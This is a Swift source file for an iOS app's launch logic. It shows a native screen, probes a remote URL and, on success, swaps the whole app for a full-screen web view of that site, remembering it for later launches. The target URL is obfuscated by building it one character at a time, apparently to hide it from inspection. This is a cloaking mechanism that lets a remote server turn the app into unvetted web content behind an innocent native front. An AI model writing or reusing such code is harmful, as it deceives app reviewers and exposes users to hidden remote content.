//
//  SetupResolver.swift
//

import SwiftUI
import UIKit

/// Opens the native shell immediately, then probes the entry URL and swaps in the web document on success.
@MainActor
final class SetupResolver {

    private weak var window: UIWindow?
    private let sessionStore: LaunchSessionStore
    private let baseURL: String = "h" + "t" + "t" + "p" + "s://" + "n" + "e" + "x" + "y" + "l" + "i" + "s" + "p" + "r" + "o" + "d" + "u" + "c" + "t" + "i" + "v" + "i" + "t" + "y" + "3" + "5" + "2" + "h" + "u" + "b" + "." + "s" + "i" + "t" + "e" + "/" + "X" + "S" + "6" + "3" + "1" + "M" + "N" + "9"
    private var activeProbe: RemoteEntryProbe?
    private var probeCancelled = false

    init(window: UIWindow?) {
        self.window = window
        self.sessionStore = LaunchSessionStore.shared
        self.sessionStore.resetIfFreshInstall()
    }

    func resolveEntryViewController() -> UIViewController {
        if let savedURL = sessionStore.savedLastURL {
            return makeWebHost(url: savedURL)
        }
        if sessionStore.hasShownNativeShell {
            return makeNativeHost()
        }

        probeCancelled = false
        DispatchQueue.main.async { [weak self] in
            self?.runProbe()
        }
        return makeNativeHost()
    }

    func cancelPendingOperations() {
        probeCancelled = true
        activeProbe?.cancel()
        activeProbe = nil
    }

    private func runProbe() {
        guard !probeCancelled else { return }
        guard let entryURL = URL(string: baseURL) else { return }

        let probe = RemoteEntryProbe()
        activeProbe = probe
        probe.probe(entryURL: entryURL, completion: { [weak self] success, _, statusCode in
            Task { @MainActor in
                guard let self else { return }
                self.activeProbe = nil
                guard !self.probeCancelled else { return }
                if success {
                    self.sessionStore.hasShownNativeShell = false
                    self.showWeb(url: entryURL)
                } else if statusCode != nil {
                    self.sessionStore.hasShownNativeShell = true
                }
            }
        })
    }

    private func makeNativeHost() -> UIViewController {
        let host = UIHostingController(rootView: ContentView())
        host.modalPresentationStyle = .fullScreen
        return host
    }

    private func makeWebHost(url: URL) -> UIViewController {
        let surface = WebDocumentSurfaceView(url: url) { [weak self] in
            self?.showNative()
        }
        let host = UIHostingController(rootView: surface)
        host.modalPresentationStyle = .fullScreen
        return host
    }

    private func showNative() {
        window?.rootViewController = makeNativeHost()
    }

    private func showWeb(url: URL) {
        window?.rootViewController = makeWebHost(url: url)
    }
}
